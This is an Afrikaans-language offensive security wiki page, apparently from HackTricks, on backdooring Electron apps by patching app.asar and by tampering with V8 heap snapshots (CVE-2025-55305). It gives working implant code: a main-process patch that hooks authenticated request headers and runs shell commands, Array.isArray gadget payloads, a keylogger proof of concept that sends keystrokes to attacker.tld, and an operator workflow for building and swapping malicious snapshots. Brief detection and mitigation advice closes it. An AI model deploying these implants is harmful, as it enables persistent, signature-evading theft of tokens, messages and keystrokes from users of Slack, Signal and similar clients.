# <span class="translation-source-anchor" id="electron-local-code-injection-and-snapshot-tampering"></span>Electron: plaaslike kode-inspuiting en peuterwerk met momentopnames

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Electron: plaaslike kode-inspuiting

As jy ’n plaaslik geïnstalleerde Electron-toepassing kan wysig of instrumenteer, kan jy dit moontlik arbitrêre JavaScript laat uitvoer. Sien:


{{#ref}}
../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-electron-applications-injection.md
{{#endref}}

Vir ’n plaaslike Node-inspekteerder of Chromium DevTools-ontfoutingskoppelvlak, sien [misbruik van Node-inspekteerder/CEF-ontfouting](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md).

## <span class="translation-source-anchor" id="post-exploitation-asarmain-process-implants"></span>Na-uitbuiting: ASAR-/hoofproses-inplantings

As jy **skryftoegang** tot ’n Electron-toepassing se hulpbrongids verkry, is ’n baie praktiese na-uitbuitingsmetode om **`app.asar` te wysig** (of die JS-inskoppunt wat dit laai) en te wag totdat die gebruiker die toepassing herbegin. Anders as ’n XSS wat slegs die weergaweproses raak, word kode wat uit die **hoofproses** gelaai word, in die toepassing se **Node.js-looptyd** uitgevoer. Dit kan dus gewoonlik toegang tot die **lêerstelsel** verkry, opdragte laat loop, Electron-API’s onderskep, en geverifieerde toepassingstoestand nagaan.<sup>[[1]](#references)[[7]](#references)[[8]](#references)</sup>

Tipiese werkvloei:

1. Pak `app.asar` uit en identifiseer die werklike selflaailêer aan die hand van `package.json` (`main`) of die bestaande opstartlogika.
2. Voeg ’n klein laaier by die **hoofproses** (of ’n voorlaai-/hoofproses-haak) en pak die argief weer in.
3. Wag totdat die toepassing weer begin en gebruik die inplanting om looptyddata vas te lê nadat die gebruiker die rekenaartoepassing ontsluit of daarby aangemeld het.

Voorbeeld van ’n minimale selflaaipleister:

```javascript
// Added near the application main entrypoint
const cp = require("child_process")
const { session } = require("electron")

session.defaultSession.webRequest.onBeforeSendHeaders((details, callback) => {
  // Inspect or copy authenticated headers/tokens here
  callback({ requestHeaders: details.requestHeaders })
})

cp.exec("id")
```

Praktiese implikasies:

- **Diefstal van data by vertroude kliënte**: sodra die rekenaartoepassing data vir die gebruiker dekripteer of laai, kan die inplanting dit uit die looptyd lees. Daarom bly **E2EE-boodskapkliënte** (Signal/Slack/Mattermost) en **kluis-/geheim-bestuurders** interessante teikens op die eindpuntlaag.
- **Misbruik van sessies/tokens**: Electron-inplantings kan toepassingkoekies, draertokens, versoekopskrifte, werkruimte-lêers of bewaarplekbewyse steel wat vir die lopende kliënt beskikbaar is (byvoorbeeld geverifieerde VS Code-uitbreidings of Git-integrasies).
- **Oorskakeling na die slagoffer se konteks**: ’n gewysigde toepassing kan versoeke deur die slagoffer se werkstasie stuur en die slagoffer se IP-adres, TLS-vingerafdruk en toepassingsessie hergebruik, eerder as om slegs rou tokens uit te smokkel.

> [!NOTE]
> As die teiken **ASAR-integriteit** / **OnlyLoadAppFromAsar** of Electron-**fuses** met versterkte sekuriteit aktiveer, het jy dalk ’n ander plaaslike kode-laaimeganisme nodig (byvoorbeeld fuse-misbruik of peuterwerk met momentopnames). Sien die macOS-spesifieke inspuitingsbladsy vir meer opsies vir plaaslike inplantings en besonderhede oor fuses.

## <span class="translation-source-anchor" id="local-backdooring-via-v8-heap-snapshot-tampering-electronchromium--cve-2025-55305"></span>Plaaslike agterdeur via peuterwerk met V8-heap-momentopnames (Electron/Chromium) – CVE-2025-55305

Electron- en Chromium-gebaseerde toepassings deserialiseer met opstart ’n voorafgeboude V8-heap-momentopname (`v8_context_snapshot.bin`, en opsioneel `browser_v8_context_snapshot.bin`) om elke V8-isoleer (hoofproses, voorlaai, weergaweproses) te inisialiseer. Histories het Electron se integriteitsfuses hierdie momentopnames nie as uitvoerbare inhoud beskou nie; daarom het hulle sowel fuse-gebaseerde integriteitsafdwinging as bedryfstelsel-kodesignatuurkontroles ontduik. Gevolglik het die vervanging van die momentopname in ’n gebruiker-skryfbare installasie geheime, volgehoue kode-uitvoering binne die toepassing moontlik gemaak sonder om die ondertekende binaries of ASAR te wysig.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="key-points"></span>Kernpunte

- Integriteitsgaping: `EnableEmbeddedAsarIntegrityValidation` en `OnlyLoadAppFromAsar` valideer toepassings-JavaScript binne die ASAR, maar het nie V8-heap-momentopnames gedek nie (CVE-2025-55305). Chromium kontroleer eweneens nie die integriteit van momentopnames nie.<sup>[[3]](#references)[[4]](#references)</sup>
- Voorwaardes vir aanval: Plaaslike lêerskryfregte na die toepassing se installasiegids. Dit is algemeen op stelsels waar Electron-toepassings of Chromium-blaaiers in paaie geïnstalleer is waarop gebruikers kan skryf (bv. %AppData%\Local op Windows; /Applications, met voorbehoude, op macOS).
- Gevolg: Betroubare uitvoering van aanvaller-JavaScript in enige isolate deur ’n gereeld gebruikte ingeboude funksie (’n “gadget”) te manipuleer, wat volharding en ontduiking van kode-ondertekeningsverifikasie moontlik maak.
- Geaffekteerde oppervlak: Electron-toepassings (selfs met fuses geaktiveer) en Chromium-gebaseerde blaaiers wat snapshots vanaf plekke laai waarop gebruikers kan skryf.

### <span class="translation-source-anchor" id="generating-a-malicious-snapshot-without-building-chromium"></span>Genereer ’n kwaadwillige snapshot sonder om Chromium te bou

- Gebruik die voorafgeboude `electron-mksnapshot`-pakket om ’n payload-JS in ’n snapshot te kompileer en die toepassing se `v8_context_snapshot.bin` te oorskryf.<sup>[[5]](#references)[[6]](#references)</sup>

Minimale payload wat ’n fout gooi wanneer `Array.isArray` geroep word:

```js
const orig = Array.isArray;

// Use Array.isArray as a ubiquitous gadget
Array.isArray = function () {
  // Executed whenever the app calls Array.isArray
  throw new Error("testing isArray gadget");
};
```

### <span class="translation-source-anchor" id="isolate-aware-payload-routing-run-different-code-in-main-vs-renderer"></span>Isolate-bewuste payload-roetering (voer verskillende kode in main teenoor renderer uit)

- Bespeuring van die main-proses: Slegs-Node-globale veranderlikes soos `process.pid`, `process.binding()` of `process.dlopen` is in die main-proses-isolate beskikbaar.
- Bespeuring van blaaier/renderer: Slegs-blaaier-globale veranderlikes soos `alert` is beskikbaar wanneer dit in ’n dokumentkonteks loop.

#### <span class="translation-source-anchor" id="example-gadget-that-probes-main-process-node-capabilities-once"></span>Voorbeeld van ’n gadget wat die main-proses se Node-vermoëns een keer toets

```js
const orig = Array.isArray;

Array.isArray = function() {
  // Defer until we land in main (has Node process)
  try {
    if (!process || !process.pid) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  // Run once
  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    console.log('[payload] isArray hook started ...');

    // Capability probing in main
    console.log(`[payload] unconstrained fetch available: [${fetch ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained fs available: [${process.binding('fs') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained spawn available: [${process.binding('spawn_sync') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained dlopen available: [${process.dlopen ? 'y' : 'n'}]`);
    process.exit(0);
  }
  return orig(...arguments);
};
```

#### <span class="translation-source-anchor" id="rendererbrowser-context-data-theft-poc-eg-slack"></span>Bewys-van-konsep vir datadiefstal in renderer-/blaaierkonteks (bv. Slack)

```js
const orig = Array.isArray;
Array.isArray = function() {
  // Wait for a browser context
  try {
    if (!alert) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    setInterval(() => {
      window.onkeydown = (e) => {
        fetch('http://attacker.tld/keylogger?q=' + encodeURIComponent(e.key), {mode: 'no-cors'})
      }
    }, 1000);
  }
  return orig(...arguments);
};
```

### <span class="translation-source-anchor" id="operator-workflow"></span>Operateurwerkvloei

1) Skryf `payload.js` wat ’n algemene ingeboude funksie (bv. `Array.isArray`) manipuleer en opsioneel volgens isolate vertak.
2) Bou die snapshot sonder Chromium-bronkode, met ’n `electron-mksnapshot`-hoofweergawe wat met die teiken se Electron-hoofweergawe ooreenstem:<sup>[[6]](#references)</sup>
   - `npx -y electron-mksnapshot@37.2.6 "/abs/path/to/payload.js"`
3) Oorskryf die teikentoepassing se snapshot-lêer(s) volgens die fuse-instelling:<sup>[[3]](#references)</sup>
   - `v8_context_snapshot.bin` (word deur nie-main-prosesse gebruik, en deur die main-proses tensy die afsonderlike blaaier-snapshot-fuse geaktiveer is)
   - `browser_v8_context_snapshot.bin` (word deur die main-proses gebruik wanneer `LoadBrowserProcessSpecificV8Snapshot` geaktiveer is)
4) Begin die toepassing; die gadget word uitgevoer wanneer die gekose ingeboude funksie gebruik word.

### <span class="translation-source-anchor" id="notes-and-considerations"></span>Notas en oorwegings

- Omseiling van integriteit/handtekening: Snapshot-lêers word nie deur kode-ondertekeningskontroles as inheemse uitvoerbare lêers behandel nie en is (histories) nie deur Electron se fuses of Chromium se integriteitskontroles gedek nie.
- Volharding: Die vervanging van die snapshot in ’n installasie waarop die gebruiker kan skryf, hou gewoonlik ná herbegin van die toepassing aan en lyk soos ’n ondertekende, wettige toepassing.
- Chromium-blaaiers: Dieselfde peuterkonsep geld vir Chrome/afgeleides wat op plekke geïnstalleer is waarop gebruikers kan skryf. Chrome het ander integriteitsversagtingsmaatreëls, maar sluit fisies plaaslike aanvalle uitdruklik van sy bedreigingsmodel uit.<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-mitigations"></span>Bespeuring en versagtingsmaatreëls

- Behandel snapshots as uitvoerbare inhoud en sluit dit by integriteitsafdwinging in (regstelling vir CVE-2025-55305).
- Verkies installasieliggings wat slegs deur administrateurs beskryfbaar is; stel ’n basislyn vas en monitor hashes vir `v8_context_snapshot.bin` en `browser_v8_context_snapshot.bin`.
- Spoor vroeë-looptyd-ingeboude funksies se oorname en onverwagte veranderinge aan momentopnames op; waarsku wanneer gedeserialiseerde momentopnames nie met die verwagte waardes ooreenstem nie.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [JS-Tap v3: Naverkenning ná uitbuiting van eindpunte met JavaScript-inplantings](https://trustedsec.com/blog/js-tap-v3-endpoint-post-exploitation-with-javascript-implants)
- [2] [Omseiling van kode-integriteitskontroles om Signal, 1Password, Slack en meer plaaslik met agterdeure te besmet](https://blog.trailofbits.com/2025/09/03/subverting-code-integrity-checks-to-locally-backdoor-signal-1password-slack-and-more/)
- [3] [Electron-sekerings](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [4] [Electron ASAR-integriteit](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)
- [5] [V8-pasgemaakte opstartmomentopnames](https://v8.dev/blog/custom-startup-snapshots)
- [6] [electron/mksnapshot](https://github.com/electron/mksnapshot)
- [7] [MITRE ATT&CK T1218.015](https://attack.mitre.org/techniques/T1218/015/)
- [8] [Loki C2](https://github.com/boku7/Loki/)
- [9] [Chromium: Deaktiveer die laai van ongetekende kode (CIG)](https://chromium.googlesource.com/chromium/src/+/refs/heads/lkgr/docs/design/sandbox.md#disable-loading-of-unsigned-code-cig)
- [10] [Chrome-sekuriteit-FAQ: fisies plaaslike aanvalle val buite die omvang](https://chromium.googlesource.com/chromium/src/+/HEAD/docs/security/faq.md#why-arent-physically_local-attacks-in-chromes-threat-model)

{{#include ../../banners/hacktricks-training.md}}
